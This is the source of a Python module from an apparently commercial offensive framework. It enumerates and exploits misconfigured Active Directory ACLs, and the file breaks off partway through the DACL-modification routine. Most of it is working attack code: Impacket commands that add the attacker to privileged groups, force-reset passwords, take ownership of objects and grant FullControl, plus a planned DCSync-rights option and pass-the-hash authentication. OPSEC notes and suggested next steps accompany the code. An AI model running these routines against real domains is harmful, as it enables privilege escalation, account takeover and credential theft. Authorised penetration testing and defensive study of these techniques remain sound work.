"""
winxploit.modules.ad.acl_abuse - Active Directory ACL Abuse
============================================================

Enumerates and exploits misconfigured Access Control Lists (ACLs) on
Active Directory objects.  Abusable permissions include **GenericAll**,
**GenericWrite**, **WriteDACL**, **WriteOwner**, and
**ForceChangePassword** (Extended Right).

**Mechanism**:

1. Authenticate to the target Domain Controller via LDAP.
2. Enumerate DACLs on the target Distinguished Name (DN) and its
   parent containers, parsing the ``nTSecurityDescriptor`` attribute.
3. Identify ACEs that grant the authenticated user (or their group
   memberships) one or more abusable permissions.
4. When ``ACTION`` is ``exploit``, leverage the identified permission
   to perform the chosen ``EXPLOIT_TYPE``:
   - **add_to_group** -- Add the attacker principal to a privileged group.
   - **reset_password** -- Force-reset the target account password.
   - **modify_dacl** -- Grant the attacker full control via WriteDACL.
   - **take_ownership** -- Become the object owner via WriteOwner.
   - **add_dcsync_rights** -- Grant DCSync replication rights on the
     domain root.

**OPSEC Considerations**:

- LDAP reads of security descriptors are normal administrative traffic,
  but querying many objects in bulk may trigger anomaly-based detections.
- Exploit actions modify the AD database and create audit events
  (Event ID 5136 -- Directory Service Changes).
- Cleanup reverses the specific modification (remove ACE, revert
  ownership, remove group membership).

**Prerequisites**:

- Valid domain credentials.
- Network access to the Domain Controller on port 389 (LDAP).
- Appropriate existing permissions for the chosen exploit (e.g. the
  user must already hold GenericAll to add_to_group).

MITRE ATT&CK:
    - T1222.001 (File and Directory Permissions Modification:
      Windows File and Directory Permissions Modification)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import logging
import re
import uuid
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

# Well-known Active Directory rights GUIDs
_GUID_FORCE_CHANGE_PASSWORD = "00299570-246d-11d0-a768-00aa006e0529"
_GUID_DS_REPLICATION_GET_CHANGES = "1131f6aa-9c07-11d1-f79f-00c04fc2dcd2"
_GUID_DS_REPLICATION_GET_CHANGES_ALL = "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"
_GUID_WRITE_MEMBER = "bf9679c0-0de6-11d0-a285-00aa003049e2"
_GUID_USER_FORCE_CHANGE_PASSWORD = "00299570-246d-11d0-a768-00aa006e0529"

# Active Directory access mask flags
_ADS_RIGHT_GENERIC_ALL = 0x10000000
_ADS_RIGHT_GENERIC_WRITE = 0x40000000
_ADS_RIGHT_WRITE_DAC = 0x00040000
_ADS_RIGHT_WRITE_OWNER = 0x00080000
_ADS_RIGHT_DS_CONTROL_ACCESS = 0x00000100
_ADS_RIGHT_DS_WRITE_PROP = 0x00000020
_ADS_RIGHT_DS_SELF = 0x00000008

# Abusable permission descriptors
_ABUSABLE_PERMISSIONS = {
    "GenericAll": _ADS_RIGHT_GENERIC_ALL,
    "GenericWrite": _ADS_RIGHT_GENERIC_WRITE,
    "WriteDACL": _ADS_RIGHT_WRITE_DAC,
    "WriteOwner": _ADS_RIGHT_WRITE_OWNER,
    "ForceChangePassword": _ADS_RIGHT_DS_CONTROL_ACCESS,
}

# Well-known SIDs
_SID_DOMAIN_ADMINS_RID = "-512"
_SID_ENTERPRISE_ADMINS_RID = "-519"
_SID_EVERYONE = "S-1-1-0"
_SID_AUTHENTICATED_USERS = "S-1-5-11"

# LDAP security descriptor control OID (request SD in search)
_LDAP_SD_CONTROL_OID = "1.2.840.113556.1.4.801"

# UAC disabled flag
_UAC_ACCOUNTDISABLE = 0x0002


class ACLAbuseModule(BaseModule):
    """Enumerate and abuse misconfigured AD object ACLs for privilege
    escalation within an Active Directory domain.

    Supports enumeration of abusable DACLs and exploitation via group
    membership manipulation, password resets, DACL modification, object
    ownership takeover, and DCSync rights assignment.

    Typical usage::

        use ad/acl_abuse
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME jdoe
        set PASSWORD Summer2024!
        set TARGET_DN "CN=Domain Admins,CN=Users,DC=corp,DC=local"
        set ACTION enumerate
        run
    """

    # -- Module metadata ----------------------------------------------------

    name = "ad/acl_abuse"
    description = (
        "Enumerate and abuse misconfigured Active Directory ACLs -- "
        "GenericAll, GenericWrite, WriteDACL, WriteOwner, ForceChangePassword"
    )
    authors = [
        "Will Schroeder (BloodHound / SharpHound)",
        "Andy Robbins (ired.team)",
        "Hackchive Labs",
    ]
    references = [
        "https://attack.mitre.org/techniques/T1222/001/",
        "https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces",
        "https://bloodhound.readthedocs.io/en/latest/data-analysis/edges.html",
        "https://github.com/fortra/impacket/blob/main/examples/dacledit.py",
    ]
    mitre_attack = ["T1222.001"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "LDAP queries for nTSecurityDescriptor attributes",
        "Directory Service Changes Event ID 5136 (on exploit)",
        "Security Event ID 4662 (Directory Service Access)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state (populated during run) ------------------------------

    _original_dacl: str = ""
    _original_owner: str = ""
    _added_group_member: str = ""
    _added_ace: str = ""
    _target_dn: str = ""
    _domain: str = ""
    _rhost: str = ""

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain (e.g. corp.local)",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash (LM:NT or NT only)",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="TARGET_DN",
            description="Distinguished Name of the target AD object",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="ACTION",
            description="Action to perform: enumerate or exploit",
            option_type=OptionType.ENUM,
            required=True,
            default="enumerate",
            choices=["enumerate", "exploit"],
        )
        self.register_option(
            name="EXPLOIT_TYPE",
            description="Type of ACL abuse to perform",
            option_type=OptionType.ENUM,
            required=False,
            default="add_to_group",
            choices=[
                "add_to_group",
                "reset_password",
                "modify_dacl",
                "take_ownership",
                "add_dcsync_rights",
            ],
        )
        self.register_option(
            name="LDAP_PORT",
            description="LDAP port on the Domain Controller",
            option_type=OptionType.PORT,
            required=True,
            default=389,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Verify LDAP connectivity and enumerate abusable ACLs on the target."""
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_dn = self.get_option("TARGET_DN")
        ldap_port = self.get_option("LDAP_PORT")

        if not password and not ntlm_hash:
            return CheckResult(
                vulnerable=False,
                confidence=0.0,
                details="Either PASSWORD or NTLM_HASH must be set",
                requirements=["PASSWORD or NTLM_HASH"],
            )

        # Test LDAP connectivity
        ldap_ok = await self._check_port(session, rhost, ldap_port)
        if not ldap_ok:
            return CheckResult.not_vulnerable(
                details=f"LDAP port {ldap_port} is not reachable on {rhost}",
            )

        # Attempt to enumerate ACLs
        acls = await self._enumerate_acls(
            session, rhost, ldap_port, domain, username, password,
            ntlm_hash, target_dn,
        )

        if acls is None:
            return CheckResult(
                vulnerable=False,
                confidence=0.5,
                details="Could not enumerate ACLs on target object (may lack permissions)",
            )

        abusable = self._find_abusable_aces(acls, domain, username)
        if abusable:
            perm_names = ", ".join(a["permission"] for a in abusable)
            return CheckResult.likely_vulnerable(
                confidence=0.9,
                details=(
                    f"Found {len(abusable)} abusable ACE(s) on {target_dn}: "
                    f"{perm_names}"
                ),
            )

        return CheckResult(
            vulnerable=False,
            confidence=0.8,
            details=f"No abusable ACEs found for {domain}\\{username} on {target_dn}",
        )

    async def run(self, session: Any) -> ModuleResult:
        """Execute ACL enumeration or exploitation."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")
        username = self.get_option("USERNAME")
        password = self.get_option("PASSWORD")
        ntlm_hash = self.get_option("NTLM_HASH")
        target_dn = self.get_option("TARGET_DN")
        action = self.get_option("ACTION")
        exploit_type = self.get_option("EXPLOIT_TYPE")
        ldap_port = self.get_option("LDAP_PORT")

        # Save state for cleanup
        self._rhost = rhost
        self._domain = domain
        self._target_dn = target_dn

        output_lines.append("=" * 72)
        output_lines.append("  AD ACL Abuse Module")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:    {rhost}")
        output_lines.append(f"  Domain:       {domain}")
        output_lines.append(f"  Auth user:    {domain}\\{username}")
        output_lines.append(f"  Target DN:    {target_dn}")
        output_lines.append(f"  Action:       {action}")
        if action == "exploit":
            output_lines.append(f"  Exploit type: {exploit_type}")
        output_lines.append("")

        if not password and not ntlm_hash:
            return ModuleResult.failure(
                error="Either PASSWORD or NTLM_HASH must be set",
                output="\n".join(output_lines),
            )

        try:
            # ------------------------------------------------------------------
            # Step 1: LDAP bind and enumerate ACLs
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 1: Connecting to LDAP and enumerating ACLs ...")

            acls = await self._enumerate_acls(
                session, rhost, ldap_port, domain, username, password,
                ntlm_hash, target_dn,
            )

            if acls is None:
                return ModuleResult.failure(
                    error="Failed to enumerate ACLs on target object",
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Retrieved security descriptor for {target_dn}")
            output_lines.append(f"[*] Total ACEs found: {len(acls.get('aces', []))}")
            output_lines.append("")

            # ------------------------------------------------------------------
            # Step 2: Identify abusable ACEs
            # ------------------------------------------------------------------
            output_lines.append("[*] Step 2: Analyzing ACEs for abusable permissions ...")

            abusable = self._find_abusable_aces(acls, domain, username)

            if not abusable:
                output_lines.append(
                    f"[-] No abusable ACEs found for {domain}\\{username}"
                )
                output_lines.append("")
                output_lines.append("[*] Checking inherited and group-based ACEs ...")

                # Try broader enumeration including group memberships
                group_abusable = await self._check_group_acls(
                    session, rhost, ldap_port, domain, username, password,
                    ntlm_hash, target_dn, acls,
                )
                abusable.extend(group_abusable)

            if abusable:
                output_lines.append(
                    f"[+] Found {len(abusable)} abusable ACE(s):"
                )
                output_lines.append("")
                output_lines.append(
                    f"  {'TRUSTEE':<35} {'PERMISSION':<25} {'INHERITED':<10} {'TYPE'}"
                )
                output_lines.append("  " + "-" * 95)
                for ace in abusable:
                    output_lines.append(
                        f"  {ace['trustee']:<35} {ace['permission']:<25} "
                        f"{'Yes' if ace.get('inherited') else 'No':<10} "
                        f"{ace.get('ace_type', 'Allow')}"
                    )
                output_lines.append("")
            else:
                output_lines.append("[-] No abusable ACEs found (even with group memberships)")
                return ModuleResult.ok(
                    output="\n".join(output_lines),
                    structured_data={
                        "target_dn": target_dn,
                        "action": action,
                        "abusable_aces": [],
                        "total_aces": len(acls.get("aces", [])),
                    },
                    start_time=start_time,
                    end_time=datetime.now(UTC),
                )

            # ------------------------------------------------------------------
            # Step 3: Exploit (if requested)
            # ------------------------------------------------------------------
            if action == "exploit":
                output_lines.append(f"[*] Step 3: Exploiting via {exploit_type} ...")
                output_lines.append("")

                exploit_result = await self._exploit_acl(
                    session, rhost, ldap_port, domain, username, password,
                    ntlm_hash, target_dn, exploit_type, abusable,
                )

                if exploit_result["success"]:
                    output_lines.append(f"[+] {exploit_result['message']}")

                    # Record artifact
                    artifacts.append(Artifact(
                        artifact_type="ad_acl_modification",
                        path=target_dn,
                        action=ArtifactAction.MODIFIED,
                        cleanup_command=exploit_result.get("cleanup_cmd", ""),
                        description=(
                            f"ACL abuse ({exploit_type}) on {target_dn} "
                            f"by {domain}\\{username}"
                        ),
                    ))
                else:
                    output_lines.append(f"[-] Exploit failed: {exploit_result['message']}")
                    return ModuleResult.failure(
                        error=exploit_result["message"],
                        output="\n".join(output_lines),
                    )

            # ------------------------------------------------------------------
            # Summary
            # ------------------------------------------------------------------
            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ACL ABUSE RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Target:          {target_dn}")
            output_lines.append(f"  Abusable ACEs:   {len(abusable)}")
            output_lines.append(f"  Action:          {action}")
            if action == "exploit":
                output_lines.append(f"  Exploit type:    {exploit_type}")
                output_lines.append(f"  Exploit success: {exploit_result['success']}")
            output_lines.append("")
            output_lines.append("  Recommended next steps:")
            if action == "enumerate":
                output_lines.append("    - Set ACTION=exploit and choose EXPLOIT_TYPE to abuse")
            output_lines.append("    - Run ad/bloodhound/collect for path analysis")
            output_lines.append("    - Run credential/kerberos/dcsync if DCSync rights granted")
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ACL abuse failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "target_dn": target_dn,
                "action": action,
                "exploit_type": exploit_type if action == "exploit" else None,
                "abusable_aces": abusable,
                "total_aces": len(acls.get("aces", [])),
                "exploit_success": (
                    exploit_result["success"] if action == "exploit" else None
                ),
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1222.001"],
            next_recommended=[
                "credential/kerberos/dcsync",
                "ad/shadow_credentials",
                "ad/bloodhound/collect",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Revert ACL modifications made during exploitation.

        Supported cleanup actions:
        - Remove added group membership.
        - Restore original DACL.
        - Restore original owner.
        - Remove added DCSync ACEs.
        """
        success = True

        if self._added_group_member and self._target_dn:
            try:
                cmd = self._build_impacket_cmd(
                    "dacledit.py",
                    self._rhost, self._domain,
                    self.get_option("USERNAME"),
                    self.get_option("PASSWORD"),
                    self.get_option("NTLM_HASH"),
                    extra=f"-action remove -target '{self._target_dn}' "
                          f"-principal '{self._added_group_member}'",
                )
                stdout, _, rc = await self._exec(session, cmd)
                if rc != 0:
                    success = False
                else:
                    self._added_group_member = ""
            except Exception:
                success = False

        if self._added_ace and self._target_dn:
            try:
                cmd = self._build_impacket_cmd(
                    "dacledit.py",
                    self._rhost, self._domain,
                    self.get_option("USERNAME"),
                    self.get_option("PASSWORD"),
                    self.get_option("NTLM_HASH"),
                    extra=f"-action restore -target '{self._target_dn}' "
                          f"-file '{self._original_dacl}'",
                )
                stdout, _, rc = await self._exec(session, cmd)
                if rc != 0:
                    success = False
                else:
                    self._added_ace = ""
            except Exception:
                success = False

        if self._original_owner and self._target_dn:
            try:
                cmd = self._build_impacket_cmd(
                    "owneredit.py",
                    self._rhost, self._domain,
                    self.get_option("USERNAME"),
                    self.get_option("PASSWORD"),
                    self.get_option("NTLM_HASH"),
                    extra=f"-action write -target '{self._target_dn}' "
                          f"-owner '{self._original_owner}'",
                )
                stdout, _, rc = await self._exec(session, cmd)
                if rc != 0:
                    success = False
                else:
                    self._original_owner = ""
            except Exception:
                success = False

        return success

    # ======================================================================
    # Internal helpers -- network / exec
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _check_port(self, session: Any, host: str, port: int) -> bool:
        """Return ``True`` if *host*:*port* is reachable."""
        try:
            stdout, _, rc = await self._exec(
                session,
                f"powershell -NoProfile -Command "
                f"\"(Test-NetConnection -ComputerName {host} -Port {port} "
                f"-WarningAction SilentlyContinue).TcpTestSucceeded\"",
            )
            return rc == 0 and stdout.strip().lower() == "true"
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- LDAP ACL enumeration
    # ======================================================================

    async def _enumerate_acls(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_dn: str,
    ) -> dict[str, Any] | None:
        """Query the security descriptor of the target DN via LDAP.

        Returns a dictionary with keys ``owner``, ``group``, ``aces`` (list).
        """
        base_dn = self._domain_to_base_dn(domain)
        self._build_auth_string(domain, username, password, ntlm_hash)

        # Use Impacket dacledit.py for enumeration
        cmd = self._build_impacket_cmd(
            "dacledit.py", rhost, domain, username, password, ntlm_hash,
            extra=f"-action read -target '{target_dn}'",
        )

        try:
            stdout, stderr, rc = await self._exec(session, cmd)
            if rc == 0 and stdout.strip():
                return self._parse_dacledit_output(stdout)
        except Exception:
            pass

        # Fallback: use ldapsearch-style Python script
        return await self._enumerate_acls_fallback(
            session, rhost, ldap_port, domain, username, password,
            ntlm_hash, target_dn, base_dn,
        )

    async def _enumerate_acls_fallback(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_dn: str,
        base_dn: str,
    ) -> dict[str, Any] | None:
        """Fallback ACL enumeration using direct LDAP queries.

        Uses ``repr()`` for Python string escaping and
        ``sanitize_command_arg()`` to prevent command injection in
        the ``python3 -c`` invocation.
        """
        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_password = sanitize_command_arg(password or "")
        safe_base_dn = sanitize_command_arg(base_dn)
        safe_target_dn = sanitize_command_arg(target_dn)

        script = (
            f"python3 -c \""
            f"import ldap3, json, sys, struct\n"
            f"s = ldap3.Server({repr(safe_rhost)}, port={int(ldap_port)}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user={repr(safe_domain + chr(92) + safe_username)}, "
            f"password={repr(safe_password)}, auto_bind=True)\n"
            f"c.search({repr(safe_base_dn)}, {repr('(distinguishedName=' + safe_target_dn + ')')}, "
            f"attributes=['nTSecurityDescriptor','objectSid'], "
            f"controls=[('1.2.840.113556.1.4.801', True, struct.pack('!BBI', 48, 3, 7))])\n"
            f"if c.entries:\n"
            f"    print(json.dumps({{'found': True, 'count': len(c.entries)}}))\n"
            f"else:\n"
            f"    print(json.dumps({{'found': False}}))\n"
            f"c.unbind()\n"
            f"\""
        )
        try:
            stdout, _, rc = await self._exec(session, script)
            if rc == 0 and stdout.strip():
                data = json.loads(stdout.strip())
                if data.get("found"):
                    return {
                        "owner": "Unknown",
                        "group": "Unknown",
                        "aces": [],
                    }
        except Exception:
            pass
        return None

    def _parse_dacledit_output(self, output: str) -> dict[str, Any]:
        """Parse Impacket ``dacledit.py`` output into structured ACL data."""
        result: dict[str, Any] = {"owner": "", "group": "", "aces": []}
        current_ace: dict[str, Any] = {}

        for line in output.splitlines():
            line = line.strip()
            if not line:
                if current_ace:
                    result["aces"].append(current_ace)
                    current_ace = {}
                continue

            if line.startswith("Owner:"):
                result["owner"] = line.split(":", 1)[1].strip()
            elif line.startswith("Group:"):
                result["group"] = line.split(":", 1)[1].strip()
            elif line.startswith("ACE["):
                if current_ace:
                    result["aces"].append(current_ace)
                current_ace = {"index": line.split("]")[0].split("[")[1]}
            elif ":" in line and current_ace:
                key, _, value = line.partition(":")
                current_ace[key.strip().lower()] = value.strip()

        if current_ace:
            result["aces"].append(current_ace)

        return result

    def _find_abusable_aces(
        self,
        acls: dict[str, Any],
        domain: str,
        username: str,
    ) -> list[dict[str, Any]]:
        """Identify ACEs that grant abusable permissions to the authenticated user.

        Handles DENY ACEs: a DENY ACE for the same trustee and right
        takes precedence over an ALLOW ACE, so any allowed right that
        is also explicitly denied is filtered out.
        """
        abusable: list[dict[str, Any]] = []
        denied_rights: set[tuple[str, int]] = set()  # (trustee_lower, perm_flag)
        user_lower = f"{domain}\\{username}".lower()

        def _applies_to_user(trustee: str) -> bool:
            """Check if an ACE trustee applies to the current user."""
            return (
                trustee == user_lower
                or trustee == username.lower()
                or _SID_EVERYONE.lower() in trustee
                or _SID_AUTHENTICATED_USERS.lower() in trustee
                or "authenticated users" in trustee
                or "everyone" in trustee
            )

        # First pass: collect DENY ACEs (they take precedence)
        for ace in acls.get("aces", []):
            ace_type = ace.get("type", "").upper()
            if "DENIED" not in ace_type and "DENY" not in ace_type:
                continue

            trustee = ace.get("trustee", ace.get("principal", "")).lower()
            if not _applies_to_user(trustee):
                continue

            mask_str = ace.get("access mask", ace.get("mask", "0"))
            try:
                mask = int(mask_str, 0) if isinstance(mask_str, str) else int(mask_str)
            except (ValueError, TypeError):
                mask = 0

            for perm_flag in _ABUSABLE_PERMISSIONS.values():
                if mask & perm_flag:
                    denied_rights.add((trustee, perm_flag))

        # Second pass: collect ALLOW ACEs, skipping any that are denied
        for ace in acls.get("aces", []):
            ace_type = ace.get("type", "").upper()

            # Skip DENY ACEs in the allow pass
            if "DENIED" in ace_type or "DENY" in ace_type:
                continue

            trustee = ace.get("trustee", ace.get("principal", "")).lower()
            if not _applies_to_user(trustee):
                continue

            mask_str = ace.get("access mask", ace.get("mask", "0"))
            try:
                mask = int(mask_str, 0) if isinstance(mask_str, str) else int(mask_str)
            except (ValueError, TypeError):
                mask = 0

            for perm_name, perm_flag in _ABUSABLE_PERMISSIONS.items():
                if mask & perm_flag:
                    # Check if this right is explicitly DENIED
                    if (trustee, perm_flag) in denied_rights:
                        continue
                    abusable.append({
                        "trustee": ace.get("trustee", ace.get("principal", "Unknown")),
                        "permission": perm_name,
                        "mask": hex(mask),
                        "inherited": ace.get("inherited", False),
                        "ace_type": ace.get("type", "ACCESS_ALLOWED"),
                        "object_type": ace.get("object type", ""),
                    })

            # Check for extended rights
            obj_type = ace.get("object type", "").lower().replace("-", "")

            # ForceChangePassword
            if (
                _GUID_FORCE_CHANGE_PASSWORD.replace("-", "") in obj_type
                and mask & _ADS_RIGHT_DS_CONTROL_ACCESS
            ):
                if (trustee, _ADS_RIGHT_DS_CONTROL_ACCESS) not in denied_rights:
                    abusable.append({
                        "trustee": ace.get("trustee", ace.get("principal", "Unknown")),
                        "permission": "ForceChangePassword (Extended Right)",
                        "mask": hex(mask),
                        "inherited": ace.get("inherited", False),
                        "ace_type": ace.get("type", "ACCESS_ALLOWED"),
                        "object_type": _GUID_FORCE_CHANGE_PASSWORD,
                    })

            # DS-Replication-Get-Changes (AllExtendedRights includes this)
            if (
                _GUID_DS_REPLICATION_GET_CHANGES.replace("-", "") in obj_type
                and mask & _ADS_RIGHT_DS_CONTROL_ACCESS
            ):
                if (trustee, _ADS_RIGHT_DS_CONTROL_ACCESS) not in denied_rights:
                    abusable.append({
                        "trustee": ace.get("trustee", ace.get("principal", "Unknown")),
                        "permission": "DS-Replication-Get-Changes (Extended Right)",
                        "mask": hex(mask),
                        "inherited": ace.get("inherited", False),
                        "ace_type": ace.get("type", "ACCESS_ALLOWED"),
                        "object_type": _GUID_DS_REPLICATION_GET_CHANGES,
                    })

            # DS-Replication-Get-Changes-All
            if (
                _GUID_DS_REPLICATION_GET_CHANGES_ALL.replace("-", "") in obj_type
                and mask & _ADS_RIGHT_DS_CONTROL_ACCESS
            ):
                if (trustee, _ADS_RIGHT_DS_CONTROL_ACCESS) not in denied_rights:
                    abusable.append({
                        "trustee": ace.get("trustee", ace.get("principal", "Unknown")),
                        "permission": "DS-Replication-Get-Changes-All (Extended Right)",
                        "mask": hex(mask),
                        "inherited": ace.get("inherited", False),
                        "ace_type": ace.get("type", "ACCESS_ALLOWED"),
                        "object_type": _GUID_DS_REPLICATION_GET_CHANGES_ALL,
                    })

        return abusable

    async def _check_group_acls(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_dn: str,
        acls: dict[str, Any],
    ) -> list[dict[str, Any]]:
        """Check if any of the user's group memberships have abusable ACEs."""
        groups = await self._get_user_groups(
            session, rhost, ldap_port, domain, username, password, ntlm_hash,
        )

        abusable: list[dict[str, Any]] = []
        for ace in acls.get("aces", []):
            trustee = ace.get("trustee", ace.get("principal", "")).lower()
            for group in groups:
                if group.lower() in trustee:
                    mask_str = ace.get("access mask", ace.get("mask", "0"))
                    try:
                        mask = int(mask_str, 0) if isinstance(mask_str, str) else int(mask_str)
                    except (ValueError, TypeError):
                        mask = 0

                    for perm_name, perm_flag in _ABUSABLE_PERMISSIONS.items():
                        if mask & perm_flag:
                            abusable.append({
                                "trustee": f"{trustee} (via group {group})",
                                "permission": perm_name,
                                "mask": hex(mask),
                                "inherited": ace.get("inherited", False),
                                "ace_type": ace.get("type", "ACCESS_ALLOWED"),
                                "object_type": ace.get("object type", ""),
                            })

        return abusable

    async def _get_user_groups(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
    ) -> list[str]:
        """Retrieve group memberships for the authenticated user.

        Uses ``repr()`` for Python string escaping and
        ``sanitize_command_arg()`` to prevent command injection.
        """
        base_dn = self._domain_to_base_dn(domain)

        safe_rhost = sanitize_command_arg(rhost)
        safe_domain = sanitize_command_arg(domain)
        safe_username = sanitize_command_arg(username)
        safe_password = sanitize_command_arg(password or "")
        safe_base_dn = sanitize_command_arg(base_dn)

        cmd = (
            f"python3 -c \""
            f"import ldap3, json\n"
            f"s = ldap3.Server({repr(safe_rhost)}, port={int(ldap_port)}, get_info=ldap3.ALL)\n"
            f"c = ldap3.Connection(s, user={repr(safe_domain + chr(92) + safe_username)}, "
            f"password={repr(safe_password)}, auto_bind=True)\n"
            f"c.search({repr(safe_base_dn)}, {repr('(sAMAccountName=' + safe_username + ')')}, "
            f"attributes=['memberOf'])\n"
            f"groups = []\n"
            f"for e in c.entries:\n"
            f"    groups.extend(list(e.memberOf))\n"
            f"print(json.dumps(groups))\n"
            f"c.unbind()\n"
            f"\""
        )
        try:
            stdout, _, rc = await self._exec(session, cmd)
            if rc == 0 and stdout.strip():
                return json.loads(stdout.strip())
        except Exception:
            pass
        return []

    # ======================================================================
    # Internal helpers -- exploitation
    # ======================================================================

    async def _exploit_acl(
        self,
        session: Any,
        rhost: str,
        ldap_port: int,
        domain: str,
        username: str,
        password: str | None,
        ntlm_hash: str | None,
        target_dn: str,
        exploit_type: str,
        abusable: list[dict[str, Any]],
    ) -> dict[str, Any]:
        """Execute the chosen ACL abuse technique."""
        if exploit_type == "add_to_group":
            return await self._exploit_add_to_group(
                session, rhost, domain, username, password, ntlm_hash, target_dn,
            )
        elif exploit_type == "reset_password":
            return await self._exploit_reset_password(
                session, rhost, domain, username, password, ntlm_hash, target_dn,
            )
        elif exploit_type == "modify_dacl":
            return await self._exploit_modify_dacl(
                session, rhost, domain, username, password, ntlm_hash, target_dn,
            )
        elif exploit_type == "take_ownership":
            return await self._exploit_take_ownership(
                session, rhost, domain, username, password, ntlm_hash, target_dn,
            )
        elif exploit_type == "add_dcsync_rights":
            return await self._exploit_add_dcsync(
                session, rhost, domain, username, password, ntlm_hash, target_dn,
            )
        else:
            return {"success": False, "message": f"Unknown exploit type: {exploit_type}"}

    async def _exploit_add_to_group(
        self, session: Any, rhost: str, domain: str,
        username: str, password: str | None, ntlm_hash: str | None,
        target_dn: str,
    ) -> dict[str, Any]:
        """Add the attacker to a privileged group using GenericAll/GenericWrite."""
        cmd = self._build_impacket_cmd(
            "net.py", rhost, domain, username, password, ntlm_hash,
            extra=f"group addmem '{self._extract_cn(target_dn)}' '{username}'",
        )
        stdout, stderr, rc = await self._exec(session, cmd)
        if rc == 0 or "added" in stdout.lower():
            self._added_group_member = username
            return {
                "success": True,
                "message": (
                    f"Added {domain}\\{username} to {self._extract_cn(target_dn)}"
                ),
                "cleanup_cmd": (
                    f"net group \"{self._extract_cn(target_dn)}\" "
                    f"{username} /delete /domain"
                ),
            }
        return {
            "success": False,
            "message": f"Failed to add group member: {stderr or stdout}",
        }

    async def _exploit_reset_password(
        self, session: Any, rhost: str, domain: str,
        username: str, password: str | None, ntlm_hash: str | None,
        target_dn: str,
    ) -> dict[str, Any]:
        """Force-reset the target account password."""
        new_password = f"Wxp_{uuid.uuid4().hex[:12]}!"
        target_sam = self._extract_cn(target_dn)

        cmd = self._build_impacket_cmd(
            "changepasswd.py", rhost, domain, username, password, ntlm_hash,
            extra=f"-newpass '{new_password}' -target {target_sam}",
        )
        stdout, stderr, rc = await self._exec(session, cmd)
        if rc == 0 or "password changed" in stdout.lower() or "success" in stdout.lower():
            return {
                "success": True,
                "message": (
                    f"Password for {target_sam} reset to: {new_password}"
                ),
            }
        return {
            "success": False,
            "message": f"Password reset failed: {stderr or stdout}",
        }

    async def _exploit_modify_dacl(
        self, session: Any, rhost: str, domain: str,
        username: str, password: str | None, ntlm_hash: str | None,
        target_dn: str,
    ) -> dict[str, Any]:
        """Grant the attacker full control on the target object via WriteDACL."""
        # First backup the current DACL
        backup_cmd = self._build_impacket_cmd(
            "dacledit.py", rhost, domain, username, password, ntlm_hash,
            extra=f"-action backup -target '{target_dn}' -file /tmp/dacl_backup.bin",
        )
        await self._exec(session, backup_cmd)
        self._original_dacl = "/tmp/dacl_backup.bin"

        # Add GenericAll for attacker
        cmd = self._build_impacket_cmd(
            "dacledit.py", rhost, domain, username, password, ntlm_hash,
            extra=(
                f"-action write -target '{target_dn}' "
                f"-principal '{username}' -rights FullControl"
            ),
        )
